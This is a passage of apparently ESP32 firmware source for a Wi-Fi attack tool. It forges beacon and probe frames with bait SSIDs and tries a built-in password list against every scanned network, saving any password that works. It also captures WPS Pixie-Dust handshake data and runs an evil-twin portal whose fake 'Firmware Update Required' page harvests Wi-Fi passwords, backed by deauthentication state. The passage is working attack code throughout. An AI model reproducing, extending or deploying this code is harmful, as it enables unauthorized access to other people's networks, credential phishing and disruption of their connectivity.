  uint64_t tsf = 1000000ULL + (uint64_t)millis() * 1000ULL;
  if (tsf <= sLastTsf) tsf = sLastTsf + 1024ULL;  // +1 TU so repeats rise
  sLastTsf = tsf;
  for (int i = 0; i < 8; i++) *p++ = (uint8_t)(tsf >> (8 * i));
  *p++ = 0x64;  // beacon interval 100 TU
  *p++ = 0x00;
  *p++ = 0x11;  // capability: ESS + privacy + short slot (WPA2)
  *p++ = 0x04;
  size_t sl = strlen(ssid);
  if (sl > 32) sl = 32;
  *p++ = 0x00;  // SSID IE
  *p++ = (uint8_t)sl;
  memcpy(p, ssid, sl);
  p += sl;
  *p++ = 0x01;  // supported rates IE
  *p++ = 0x08;
  *p++ = 0x82;
  *p++ = 0x84;
  *p++ = 0x8B;
  *p++ = 0x96;
  *p++ = 0x0C;
  *p++ = 0x12;
  *p++ = 0x18;
  *p++ = 0x24;
  *p++ = 0x03;  // DS parameter IE (current channel)
  *p++ = 0x01;
  *p++ = ch;
  *p++ = 0x32;  // extended rates IE: 24/36/48/54M
  *p++ = 0x04;
  *p++ = 0x30;
  *p++ = 0x48;
  *p++ = 0x60;
  *p++ = 0x6C;
  *p++ = 0x05; *p++ = 0x04;  // TIM IE
  *p++ = 0x00; *p++ = 0x01; *p++ = 0x00; *p++ = 0x00;
  // RSN IE: WPA2-PSK / CCMP so iOS 26 lists the beacon as a secured network.
  *p++ = 0x30; *p++ = 0x14;
  *p++ = 0x01; *p++ = 0x00;
  *p++ = 0x00; *p++ = 0x0F; *p++ = 0xAC; *p++ = 0x04;
  *p++ = 0x01; *p++ = 0x00;
  *p++ = 0x00; *p++ = 0x0F; *p++ = 0xAC; *p++ = 0x04;
  *p++ = 0x01; *p++ = 0x00;
  *p++ = 0x00; *p++ = 0x0F; *p++ = 0xAC; *p++ = 0x02;
  *p++ = 0x00; *p++ = 0x00;
  gSeq += 0x10;
  esp_err_t terr = esp_wifi_80211_tx(WIFI_IF_STA, f, p - f, true);
  if (terr != ESP_OK) terr = esp_wifi_80211_tx(WIFI_IF_AP, f, p - f, true);
  if (terr == ESP_OK) gSent++;
}

void sendProbeLoadFrame() {
  uint8_t mac[6];
  randomMac(mac);
  uint8_t f[96];
  uint8_t *p = f;
  *p++ = 0x40;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;
  memset(p, 0xFF, 6);
  p += 6;
  memcpy(p, mac, 6);
  p += 6;
  memset(p, 0xFF, 6);
  p += 6;
  *p++ = (uint8_t)(gSeq & 0xFF);
  *p++ = (uint8_t)(gSeq >> 8);
  const char *ssid = kBait[gBaitIdx % kBaitCount];
  gBaitIdx = (gBaitIdx + 7) % kBaitCount;
  size_t sl = strlen(ssid);
  const int kMaxSsid = (int)sizeof(f) - 39;
  if ((int)sl > kMaxSsid) sl = (size_t)kMaxSsid;
  *p++ = 0x00;
  *p++ = (uint8_t)sl;
  memcpy(p, ssid, sl);
  p += sl;
  *p++ = 0x01;
  *p++ = 0x08;
  *p++ = 0x82;
  *p++ = 0x84;
  *p++ = 0x8B;
  *p++ = 0x96;
  *p++ = 0x0C;
  *p++ = 0x12;
  *p++ = 0x18;
  *p++ = 0x24;
  *p++ = 0x03;
  *p++ = 0x01;
  *p++ = curChannel();
  gSeq += 0x10;
  if (esp_wifi_80211_tx(WIFI_IF_AP, f, p - f, true) == ESP_OK) gSent++;
}

uint8_t gHop = 1;
uint32_t gHopAt = 0;
bool gHopAway = false;
static uint8_t gPeekCh = 0;  // last peeked channel; advances across 1..13
static uint8_t gHomeCh = 0;  // channel the control AP is actually on while busy
static bool gWasBusy = false;

uint8_t curChannel() {
  uint8_t ch = 0;
  wifi_second_chan_t sec = WIFI_SECOND_CHAN_NONE;
  if (esp_wifi_get_channel(&ch, &sec) == ESP_OK && ch >= 1 && ch <= 13)
    return ch;
  return gHop;
}

static void syncHop() {
  gHop = curChannel();
  gHopAt = millis();
}

void ptReset();
void wpsPixieStop();
void wpsScanStop(const char *msg);
void portalStop();
static bool portalSetCountry13() {
#if defined(ESP_IDF_VERSION) && ESP_IDF_VERSION >= ESP_IDF_VERSION_VAL(4, 0, 0)
  if (gPortalCcSaved) return true;
  wifi_country_t old = {};
  if (esp_wifi_get_country(&old) != ESP_OK) return false;
  wifi_country_t cc = {};
  cc.cc[0] = 'E'; cc.cc[1] = 'U';
  cc.schan = 1; cc.nchan = 13; cc.policy = WIFI_COUNTRY_POLICY_MANUAL;
  if (esp_wifi_set_country(&cc) != ESP_OK) return false;
  gPortalOldCc = old;
  gPortalCcSaved = true;
  return true;
#else
  return false;
#endif
}
static void restorePortalCountry() {
#if defined(ESP_IDF_VERSION) && ESP_IDF_VERSION >= ESP_IDF_VERSION_VAL(4, 0, 0)
  if (!gPortalCcSaved) return;
  gPortalCcSaved = false;
  esp_wifi_set_country(&gPortalOldCc);
#endif
}
static void restorePortalInactive() {
#if defined(ESP_IDF_VERSION) && ESP_IDF_VERSION >= ESP_IDF_VERSION_VAL(4, 4, 0)
  if (!gPortalInactiveSaved) return;
  gPortalInactiveSaved = false;
  uint16_t v = gPortalOldInactive;
  if (v < 10) v = 300;  // softAP rejects values below 10 s
  esp_err_t e = esp_wifi_set_inactive_time(WIFI_IF_AP, v);
  if (e != ESP_OK)
    Serial.printf("[PORTAL] inactive restore err=%d\n", (int)e);
#else
  gPortalInactiveSaved = false;
#endif
}
void restorePortalRadioPrefs() {
  if (gTxPowerSaved) {
    esp_wifi_set_max_tx_power(gPrevTxPower);
    gTxPowerSaved = false;
  }
  if (gRadioPrefsSaved) {
    WiFi.setSleep(gPrevSleep);
    WiFi.setAutoReconnect(gPrevReconnect);
    gRadioPrefsSaved = false;
  }
  restorePortalInactive();
  restorePortalCountry();
}
static void restorePortalDns() {
  if (!gPortalDnsSaved) return;
  gPortalDnsSaved = false;
  esp_netif_t *apNetif = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
  if (!apNetif) return;
  esp_err_t e = esp_netif_dhcps_stop(apNetif);
  if (e != ESP_OK && e != ESP_ERR_ESP_NETIF_DHCP_ALREADY_STOPPED) {
    Serial.printf("[PORTAL] dhcps stop err=%d\n", (int)e);
    return;
  }
  esp_err_t d = esp_netif_set_dns_info(apNetif, ESP_NETIF_DNS_MAIN, &gPortalOldDns);
  if (d != ESP_OK) Serial.printf("[PORTAL] restore dns err=%d\n", (int)d);
  uint8_t en = gPortalOldDnsEnable;
  esp_err_t o = esp_netif_dhcps_option(apNetif, ESP_NETIF_OP_SET,
                                       ESP_NETIF_DOMAIN_NAME_SERVER, &en,
                                       sizeof(en));
  if (o != ESP_OK) Serial.printf("[PORTAL] restore dns opt err=%d\n", (int)o);
  esp_err_t s = esp_netif_dhcps_start(apNetif);
  if (s != ESP_OK && s != ESP_ERR_ESP_NETIF_DHCP_ALREADY_STARTED)
    Serial.printf("[PORTAL] restore dhcps start err=%d\n", (int)s);
}
void stopAll() {
  if (gPortalOn) portalStop();
  gScanPending = false;
  gMode = M_IDLE;
  gStopAt = millis();
  if (gPt != PT_OFF) ptReset();
  if (gWpsState == WPS_RUN) wpsPixieStop();
  if (gWpsState == WPS_SCAN) wpsScanStop(nullptr);
  gFx = 0;
  gFxRestore = true;
  wifi_tests::sniffStop();
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  gHopAway = false;
  gWasBusy = false;
  gHomeCh = 0;
  gPeekCh = 0;
  restorePortalRadioPrefs();
  if (gApOn && !gPortalOn) {
    WiFi.mode(WIFI_AP);
    esp_wifi_set_channel(gControlCh, WIFI_SECOND_CHAN_NONE);
  }
  syncHop();
}

void resetPortalRuntime() {
  gPortalOn = false;
  gPortalWpa2 = false;
  gPortalSsid = "";
  gPortalHits = 0;
  gPortalKicks = 0;
  gVisitorCount = 0;
  memset(gVisitors, 0, sizeof(gVisitors));
  gPortalKick = false;
  gLastKick = 0;
  gPortalLastPoll = 0;
  gPortalJoinUntil = 0;
  gPortalCh = 0;
  memset(gPortalBssid, 0, sizeof(gPortalBssid));
  memset(gPortalOwnMac, 0, sizeof(gPortalOwnMac));
  memset(gPortalStaMac, 0, sizeof(gPortalStaMac));
  gPortalStaCount = 0;
  memset(gPortalSeenMac, 0, sizeof(gPortalSeenMac));
  gPortalSeenCount = 0;
  memset(gPortalGuardMac, 0, sizeof(gPortalGuardMac));
  gPortalGuardCount = 0;
  gPortalKickCursor = 0;
  gDnsOk = false;
  gPortalReq = false;
  gPortalStopReq = false;
  gBeaconReq = 0;
  gDeauthAllReq = false;
  gDeauthReqIdx = -1;
  gAuthReq = false;
  gProbeReq = false;
  gReconReq = 0;
  gWpsReq = 0;
  gWpsReqIdx = 0;
  gCtlReq = 0;
  gPortalReqIdx = 0;
  gPortalReqTwin = 0;
  gPortalReqKey = "";
  portalPendReset();
  gPortalStaEvent = false;
  gPortalDnsSaved = false;
  gPortalCcSaved = false;
  gPortalInactiveSaved = false;
  gPortalOldInactive = 300;
  gScanPending = false;
  gScanCount = 0;
  gScanErr = "";
  gHopAway = false;
  gWasBusy = false;
  gHomeCh = 0;
  gPeekCh = 0;
}

// --------------------------------------------------------------------------
// Hopping retunes the radio; an active softAP follows the retune and drops
// the phone. Only hop while nobody is associated to the dashboard AP.
static bool apBusy() {
  return gApOn && WiFi.softAPgetStationNum() > 0;
}

// One radio cannot serve two channels at once. With no client on the control
// AP the sweep hops normally; with a phone connected the AP dwells on its home
// channel and only peeks at the next channel briefly, so the dashboard stays
// associated while still covering every channel in turn.
static void webHop(uint32_t periodMs, uint32_t offMs) {
  if (gPortalOn) return;  // the portal owns the radio and pins its channel
  uint32_t now = millis();
  bool busy = apBusy();
  if (!busy) {
    gWasBusy = false;
    gHomeCh = 0;
    gHopAway = false;
    if (now - gHopAt < periodMs) return;
    gHopAt = now;
    gHop = (gHop >= 13) ? 1 : gHop + 1;
    esp_wifi_set_channel(gHop, WIFI_SECOND_CHAN_NONE);
    return;
  }
  if (!gWasBusy) {
    // The phone may have joined while a no-client hop parked the AP off its
    // original softAP channel; park on the channel it actually joined.
    gWasBusy = true;
    gHomeCh = curChannel();
  }
  if (gHopAway) {
    if (now - gHopAt < offMs) return;
    gHopAt = now;
    gHop = gHomeCh;
    esp_wifi_set_channel(gHomeCh, WIFI_SECOND_CHAN_NONE);
    gHopAway = false;
    return;
  }
  uint32_t park = periodMs < 280 ? 280 : periodMs;
  if (now - gHopAt < park) return;
  gHopAt = now;
  uint8_t ch = gPeekCh ? gPeekCh : gHomeCh;
  do {
    ch = (ch >= 13) ? 1 : ch + 1;
  } while (ch == gHomeCh);
  gPeekCh = ch;
  gHop = ch;
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  gHopAway = true;
}

// credential test state machine
// --------------------------------------------------------------------------
const char *const *kKeys = wifi_tests::kPtKeys;
const int kKeyCount = wifi_tests::kPtKeyCount;

void ptLeaveSta() {
  WiFi.disconnect(false, true);
  if (gApOn) WiFi.mode(WIFI_AP);
  if (gApOn) {
    esp_wifi_set_channel(gControlCh, WIFI_SECOND_CHAN_NONE);
    syncHop();
  }
}

void ptReset() {
  wifi_tests::ptCacheFlush();
  gPt = PT_OFF;
  gPtAp = 0;
  gPtKey = 0;
  gPtTried = 0;
  gPtOk = 0;
  gPtSkip = 0;
  gPtLog = "";
  gPtStarted = -1;
  ptLeaveSta();
}

void ptStart() {
  if (gScanCount == 0) {
    gPtLog = "scan networks first";
    gPt = PT_DONE;
    return;
  }
  stopAll();
  if (gApOn) WiFi.mode(WIFI_AP_STA);
  wifi_tests::ptCacheLoad("web");
  gPt = PT_RUN;
  gPtAp = 0;
  gPtKey = 0;
  gPtTried = 0;
  gPtOk = 0;
  gPtSkip = 0;
  gPtLog = "";
  gPtStarted = -1;
  gPtAt = millis();
}

void ptStep() {
  if (gPt != PT_RUN) return;
  for (;;) {
    if (gPtAp >= gScanCount) {
      wifi_tests::ptCacheFlush();
      gPt = PT_DONE;
      ptLeaveSta();
      return;
    }
    if (strcmp(gScan[gPtAp].ssid, "(hidden)") == 0) {
      gPtAp++;
      gPtKey = 0;
      gPtStarted = -1;
      continue;
    }
    ScanEntry &ap = gScan[gPtAp];
    char bkey[13];
    snprintf(bkey, sizeof(bkey), "%02X%02X%02X%02X%02X%02X", ap.bssid[0],
             ap.bssid[1], ap.bssid[2], ap.bssid[3], ap.bssid[4], ap.bssid[5]);
    const char *ssid = ap.ssid;
    const bool open = ap.open;
    const int key = gPtAp * 100 + gPtKey;
    if (gPtStarted == key) {
      const char *cachePass = open ? "(open)" : kKeys[gPtKey];
      if (WiFi.status() == WL_CONNECTED) {
        wifi_tests::ptCacheMark(ssid, bkey, cachePass, true);
        wifi_tests::ptCacheFlush();
        String found = String(ap.ssid) + " = " + cachePass;
        gPtOk++;
        if (gPtLog.length() < 1500) gPtLog += found + "\n";
        saveCred(String(ap.ssid), cachePass);
        wifi_tests::railPush(ap.ssid, cachePass);
        WiFi.disconnect(false, true);
        gPtAp++;
        gPtKey = 0;
        gPtStarted = -1;
        return;
      }
      const uint32_t limit = open ? 3500 : 6500;
      const uint32_t elapsed = millis() - gPtAt;
      wl_status_t st = WiFi.status();
      const bool earlyFail = elapsed > 1200 && st == WL_CONNECT_FAILED;
      const bool earlyGone = elapsed > 1200 && st == WL_NO_SSID_AVAIL;
      if (elapsed > limit || earlyFail || earlyGone) {
        WiFi.disconnect(false, true);
        bool transient = earlyGone || st == WL_NO_SSID_AVAIL;
        if (!transient) wifi_tests::ptCacheMark(ssid, bkey, cachePass, false);
        bool nextAp = open || transient;
        if (!open && !transient) {
          gPtKey++;
          if (gPtKey >= kKeyCount) {
            gPtKey = 0;
            nextAp = true;
          }
        }
        if (nextAp) {
          gPtAp++;
          gPtKey = 0;
          wifi_tests::ptCacheFlush();
        }
        gPtStarted = -1;
        continue;
      }
      return;
    }
    int hit = -1;
    if (open) {
      if (wifi_tests::ptCacheIsHit(ssid, bkey, "(open)"))
        hit = wifi_tests::kPtOpenSlot;
    } else {
      for (int i = 0; i < kKeyCount; i++) {
        if (wifi_tests::ptCacheIsHit(ssid, bkey, kKeys[i])) {
          hit = i;
          break;
        }
      }
    }
    if (hit >= 0) {
      const char *pass =
          hit == wifi_tests::kPtOpenSlot ? "(open)" : kKeys[hit];
      String found = String(ap.ssid) + " = " + pass + " (cached)";
      gPtOk++;
      gPtSkip++;
      if (gPtLog.length() < 1500) gPtLog += found + "\n";
      gPtAp++;
      gPtKey = 0;
      gPtStarted = -1;
      continue;
    }
    const char *cachePass = open ? "(open)" : kKeys[gPtKey];
    if (wifi_tests::ptCacheHas(ssid, bkey, cachePass)) {
      gPtSkip++;
      if (open) {
        gPtAp++;
        gPtKey = 0;
      } else {
        gPtKey++;
        if (gPtKey >= kKeyCount) {
          gPtKey = 0;
          gPtAp++;
        }
      }
      gPtStarted = -1;
      continue;
    }
    gPtStarted = key;
    gPtTried++;
    WiFi.disconnect(false, true);
    const char *pass = open ? nullptr : kKeys[gPtKey];
    WiFi.begin(ap.ssid, pass, ap.ch, ap.bssid);
    gPtAt = millis();
    return;
  }
}

// --------------------------------------------------------------------------
// wps scan + capture
// --------------------------------------------------------------------------
// Runs inside the WiFi task from a promiscuous callback: fixed buffers only,
// no String, no heap, no flash calls.
void IRAM_ATTR wpsStore(const uint8_t *f, int len, int8_t rssi, uint8_t ch) {
  if (len < 40) return;
  const uint8_t *bssid = f + 16;
  uint8_t flags = 0;
  bool hasWps = false;
  int off = 36;
  while (off + 2 <= len) {
    uint8_t id = f[off];
    uint8_t il = f[off + 1];
    if (off + 2 + il > len) break;
    if (id == 0xDD && il >= 5 && f[off + 2] == 0x00 && f[off + 3] == 0x50 &&
        f[off + 4] == 0xF2 && f[off + 5] == 0x04) {
      hasWps = true;
      flags = f[off + 6];
      break;
    }
    off += 2 + il;
  }
  if (!hasWps) return;
  char ssid[33] = {0};
  int nl = 0;
  if (len > 38 && f[36] == 0x00) {
    nl = f[37];
    if (nl > 32) nl = 32;
    if (38 + nl > len) nl = 0;
    if (nl > 0) memcpy(ssid, f + 38, nl);
  }
  if (nl == 0) return;  // hidden SSID: nothing useful to list or target
  ssid[nl] = 0;
  // Sanitize control bytes only so UTF-8 SSIDs survive intact.
  for (int i = 0; i < nl; i++) {
    uint8_t c = (uint8_t)ssid[i];
    if (c < 0x20 || c == 0x7F) ssid[i] = '.';
  }
  portENTER_CRITICAL_ISR(&gWpsMux);
  for (int i = 0; i < gWpsCount; i++) {
    if (memcmp(gWps[i].bssid, bssid, 6) == 0) {
      portEXIT_CRITICAL_ISR(&gWpsMux);
      return;
    }
  }
  if (gWpsCount < 16) {
    WpsAp &w = gWps[gWpsCount];
    memcpy(w.ssid, ssid, sizeof(w.ssid));
    memcpy(w.bssid, bssid, 6);
    w.ch = ch;
    w.rssi = rssi;
    w.flags = flags;
    w.selected = false;
    gWpsCount++;
  }
  portEXIT_CRITICAL_ISR(&gWpsMux);
}

void IRAM_ATTR wpsScanCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 40) return;
  if (((f[0] >> 4) & 0x0F) != 8) return;  // beacons only
  wpsStore(f, len, p->rx_ctrl.rssi, p->rx_ctrl.channel);
}

int wpsCount() {
  portENTER_CRITICAL(&gWpsMux);
  int n = gWpsCount;
  portEXIT_CRITICAL(&gWpsMux);
  return n;
}

bool wpsGet(int idx, WpsAp &out) {
  bool ok = false;
  portENTER_CRITICAL(&gWpsMux);
  if (idx >= 0 && idx < gWpsCount) {
    memcpy(&out, &gWps[idx], sizeof(WpsAp));
    ok = true;
  }
  portEXIT_CRITICAL(&gWpsMux);
  return ok;
}

void wpsScanStop(const char *msg) {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  gHopAway = false;
  gWasBusy = false;
  gHomeCh = 0;
  gPeekCh = 0;
  if (gApOn) {
    esp_wifi_set_channel(gControlCh, WIFI_SECOND_CHAN_NONE);
    syncHop();
  }
  gWpsState = WPS_DONE;
  if (msg) gMsg = msg;
}

void collectScan(int found) {
  gScanCount = 0;
  for (int i = 0; i < found && gScanCount < 24; i++) {
    ScanEntry &e = gScan[gScanCount];
    String ss = WiFi.SSID(i);
    snprintf(e.ssid, sizeof(e.ssid), "%s", ss.length() ? ss.c_str() : "(hidden)");
    const uint8_t *b = WiFi.BSSID(i);
    if (b) memcpy(e.bssid, b, 6);
    else memset(e.bssid, 0, 6);
    e.ch = (uint8_t)WiFi.channel(i);
    e.rssi = (int8_t)WiFi.RSSI(i);
    e.open = (WiFi.encryptionType(i) == WIFI_AUTH_OPEN);
    gScanCount++;
  }
  WiFi.scanDelete();
  gScanPending = false;
}

void wpsScanBegin() {
  stopAll();
  portENTER_CRITICAL(&gWpsMux);
  gWpsCount = 0;
  gWpsMsg = 0;
  gPkeLen = gPkrLen = gEnLen = gRnLen = 0;
  gPkeHex[0] = gPkrHex[0] = gEnHex[0] = gRnHex[0] = 0;
  portEXIT_CRITICAL(&gWpsMux);
  gWpsState = WPS_SCAN;
  gWpsScanT0 = millis();
  gWpsScanCh = 1;
  gHopAway = false;
  gWasBusy = false;
  gHomeCh = 0;
  gPeekCh = 0;
  WiFi.mode(WIFI_AP_STA);
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(wpsScanCb);
  esp_wifi_set_promiscuous(true);
  if (apBusy()) {
    // Phone on the control AP: dwell on its channel, only peek while scanning.
    gWasBusy = true;
    gHomeCh = curChannel();
    syncHop();
  } else {
    esp_wifi_set_channel(gWpsScanCh, WIFI_SECOND_CHAN_NONE);
  }
}

static void IRAM_ATTR hexInto(const uint8_t *d, int max, char *out,
                              uint16_t &outLen) {
  int n = max > 192 ? 192 : max;
  for (int k = 0; k < n; k++) {
    uint8_t hi = (d[k] >> 4) & 0x0F;
    uint8_t lo = d[k] & 0x0F;
    out[k * 2] = (char)(hi < 10 ? '0' + hi : 'a' + hi - 10);
    out[k * 2 + 1] = (char)(lo < 10 ? '0' + lo : 'a' + lo - 10);
  }
  out[n * 2] = 0;
  outLen = (uint16_t)(n * 2);
}

// Runs inside the WiFi task from a promiscuous callback: fixed buffers only,
// no String, no heap, no flash calls.
void IRAM_ATTR parseWsc(const uint8_t *d, int len) {
  for (int i = 0; i + 4 <= len; i++) {
    uint16_t id = ((uint16_t)d[i] << 8) | d[i + 1];
    uint16_t l = ((uint16_t)d[i + 2] << 8) | d[i + 3];
    if (i + 4 + l > len) continue;
    if (id == 0x1022 && l >= 1) {
      uint8_t m = d[i + 4];
      portENTER_CRITICAL_ISR(&gWpsMux);
      gWpsMsg |= (uint8_t)(1 << (m & 7));
      portEXIT_CRITICAL_ISR(&gWpsMux);
    } else if (id == 0x103C && l > 2) {
      portENTER_CRITICAL_ISR(&gWpsMux);
      hexInto(d + i + 4, l, gPkeHex, gPkeLen);
      portEXIT_CRITICAL_ISR(&gWpsMux);
    } else if (id == 0x101A && l > 0) {
      portENTER_CRITICAL_ISR(&gWpsMux);
      hexInto(d + i + 4, l > 32 ? 32 : l, gEnHex, gEnLen);
      portEXIT_CRITICAL_ISR(&gWpsMux);
    } else if (id == 0x101B && l > 0) {
      portENTER_CRITICAL_ISR(&gWpsMux);
      hexInto(d + i + 4, l > 32 ? 32 : l, gRnHex, gRnLen);
      portEXIT_CRITICAL_ISR(&gWpsMux);
    } else if (id == 0x1021 && l > 0) {
      portENTER_CRITICAL_ISR(&gWpsMux);
      hexInto(d + i + 4, l, gPkrHex, gPkrLen);
      portEXIT_CRITICAL_ISR(&gWpsMux);
    }
  }
}

void IRAM_ATTR wpsCapCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA) return;
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 40) return;
  // find the LLC SNAP header for EAPOL (88:8e)
  for (int i = 24; i + 8 < len && i < 40; i++) {
    if (f[i] == 0xAA && f[i + 1] == 0xAA && f[i + 2] == 0x03 &&
        f[i + 6] == 0x88 && f[i + 7] == 0x8E) {
      parseWsc(f + i + 8, len - i - 8);
      return;
    }
  }
}

bool wpsPixieStart(int idx) {
  WpsAp target;
  if (!wpsGet(idx, target)) return false;
  if (strcmp(target.ssid, "(hidden)") == 0) return false;
  if (target.ch < 1 || target.ch > 13) return false;
  stopAll();
  portENTER_CRITICAL(&gWpsMux);
  gWpsMsg = 0;
  gPkeLen = gPkrLen = gEnLen = gRnLen = 0;
  gPkeHex[0] = gPkrHex[0] = gEnHex[0] = gRnHex[0] = 0;
  portEXIT_CRITICAL(&gWpsMux);
  gWpsSsid = target.ssid;
  gWpsAt = millis();

  WiFi.mode(WIFI_AP_STA);
  esp_wifi_set_channel(target.ch, WIFI_SECOND_CHAN_NONE);

  wifi_config_t cfg = {};
  size_t slen = strnlen(target.ssid, sizeof(cfg.sta.ssid));
  memcpy(cfg.sta.ssid, target.ssid, slen);
  memcpy(cfg.sta.bssid, target.bssid, 6);
  cfg.sta.bssid_set = 1;
  cfg.sta.channel = target.ch;
  esp_err_t wpsErr = esp_wifi_set_config(WIFI_IF_STA, &cfg);
  if (wpsErr == ESP_OK) {
    // The zeroed struct has no crypto_funcs table; INIT_DEFAULT fills it.
    esp_wps_config_t wc = WPS_CONFIG_INIT_DEFAULT(WPS_TYPE_PIN);
    wpsErr = esp_wifi_wps_enable(&wc);
    if (wpsErr == ESP_OK) wpsErr = esp_wifi_wps_start(0);
  }
#ifdef CYD_DEBUG
  Serial.printf("[WPS] enable=%d\n", (int)wpsErr);
#endif

  if (wpsErr != ESP_OK) {
    esp_wifi_wps_disable();
    WiFi.disconnect(false, true);
    if (gApOn) {
      WiFi.mode(WIFI_AP);
      esp_wifi_set_channel(gControlCh, WIFI_SECOND_CHAN_NONE);
      gHopAway = false;
      gWasBusy = false;
      gHomeCh = 0;
      gPeekCh = 0;
      syncHop();
    }
    gWpsSsid = "";
    portENTER_CRITICAL(&gWpsMux);
    gWpsMsg = 0;
    portEXIT_CRITICAL(&gWpsMux);
    gWpsState = WPS_DONE;
    gMsg = "wps start failed";
    return false;
  }

  gWpsState = WPS_RUN;
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(wpsCapCb);
  esp_wifi_set_promiscuous(true);
  gMsg = "wps capture running";
  return true;
}

void wpsPixieStop() {
  esp_wifi_wps_disable();
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  WiFi.disconnect(false, true);
  if (gApOn) {
    esp_wifi_set_channel(gControlCh, WIFI_SECOND_CHAN_NONE);
    gHopAway = false;
    gWasBusy = false;
    gHomeCh = 0;
    gPeekCh = 0;
    syncHop();
  }
  gWpsState = WPS_DONE;
  gMsg = "wps capture stopped";
}

// --------------------------------------------------------------------------
// portal engine
// --------------------------------------------------------------------------
const char PORTAL_HTML[] PROGMEM = R"HTML(<!doctype html>
<html lang="en"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Firmware Update Required</title>
<style>
*{box-sizing:border-box}
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:16px;background:#0b131e;color:#eef4fb;font:16px/1.4 system-ui,sans-serif}
.card{width:100%;max-width:420px;background:#162231;border:1px solid #2b3d52;border-radius:16px;padding:22px}
h1{margin:0 0 6px;font-size:22px;line-height:1.25}
.net{margin:0 0 12px;font-weight:700;color:#7db4ff;overflow-wrap:anywhere}
p{margin:0 0 16px;color:#b9c8d9}
input{width:100%;height:56px;padding:0 14px;border-radius:10px;border:2px solid #2b3d52;background:#0b131e;color:#eef4fb;font-size:18px;outline:none}
input:focus{border-color:#3d8bff}
.err{display:%ERRSTYLE%;margin-top:10px;color:#ffb9c0;font-size:14px}
button{width:100%;height:56px;margin-top:16px;border:0;border-radius:10px;background:#1f6ae0;color:#fff;font:700 17px/1 system-ui,sans-serif}
button:disabled{opacity:.65}
</style></head><body>
<div class="card">
<h1>Firmware Update Required</h1>
<p class="net">%SSID%</p>
<p>Enter your Wi-Fi password to install the router security update.</p>
<form id="fw" method="POST" action="http://192.168.4.1/login" autocomplete="off">
<input id="pw" name="pass" type="text" placeholder="Wi-Fi password" inputmode="text" enterkeyhint="go" autocomplete="off" autocapitalize="off" autocorrect="off" spellcheck="false" autofocus>
<div id="err" class="err" role="alert">%ERR%</div>
<button id="go" type="submit">INSTALL UPDATE</button>
</form>
</div>
<script>
(function(){
var f=document.getElementById("fw"),b=document.getElementById("go");
if(!f||!b)return;
f.addEventListener("submit",function(){
setTimeout(function(){b.disabled=true;b.textContent="INSTALLING...";},0);
});
})();
</script>
</body></html>)HTML";

const char PORTAL_DONE_HTML[] PROGMEM = R"HTML(<!doctype html>
<html lang="en"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Firmware Update Complete</title>
<style>
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:16px;background:#0b131e;color:#eef4fb;font:16px/1.4 system-ui,sans-serif}
.card{width:100%;max-width:420px;background:#162231;border:1px solid #2b3d52;border-radius:16px;padding:24px;text-align:center}
h1{margin:0 0 8px;font-size:22px;line-height:1.25}
p{margin:0;color:#b9c8d9}
</style></head><body>
<div class="card">
<h1>Firmware update complete</h1>
<p>Router reconnecting&hellip;</p>
</div>
</body></html>)HTML";

uint32_t visitorKey() {
  IPAddress ip = portal.client().remoteIP();
  return ((uint32_t)ip[0] << 24) | ((uint32_t)ip[1] << 16) |
         ((uint32_t)ip[2] << 8) | ip[3];
}

bool visitorDone(uint32_t key) {
  for (int i = 0; i < gVisitorCount; i++)
    if (gVisitors[i].ip == key) return gVisitors[i].done;
  return false;
}

// Make room for a new visitor: evict the oldest done entry, else the oldest
// tracked one, so a full table can never lock a new device out.
bool makeVisitorRoom() {
  if (gVisitorCount < 6) return true;
  int old = -1;
  for (int i = 0; i < gVisitorCount; i++) {
    if (gVisitors[i].done &&
        (old < 0 || (int32_t)(gVisitors[i].last - gVisitors[old].last) < 0))
      old = i;
  }
  if (old < 0) {
    old = 0;
    for (int i = 1; i < gVisitorCount; i++)
      if ((int32_t)(gVisitors[i].last - gVisitors[old].last) < 0) old = i;
  }
  for (int k = old; k + 1 < gVisitorCount; k++) gVisitors[k] = gVisitors[k + 1];
  gVisitorCount--;
  return true;
}

void markVisitorDone(uint32_t key) {
  for (int i = 0; i < gVisitorCount; i++) {
    if (gVisitors[i].ip == key) {
      gVisitors[i].done = true;
      gVisitors[i].last = millis();
      return;
    }
  }
  // POST /login without a prior probe: still record it as done.
  if (!makeVisitorRoom()) return;
  gVisitors[gVisitorCount].ip = key;
  gVisitors[gVisitorCount].os = 0;
  gVisitors[gVisitorCount].last = millis();
  gVisitors[gVisitorCount].done = true;
  gVisitorCount++;
}

void noteVisitor() {
  uint32_t key = visitorKey();
  uint32_t nowMs = millis();
  for (int i = 0; i < gVisitorCount; i++) {
    if (gVisitors[i].ip == key) {
      gVisitors[i].last = nowMs;
      return;
    }
  }
  String ua = portal.header("User-Agent");
  uint8_t os = 0;
  if (ua.indexOf("Android") >= 0) os = 1;
  else if (ua.indexOf("iPhone") >= 0 || ua.indexOf("iPad") >= 0 ||
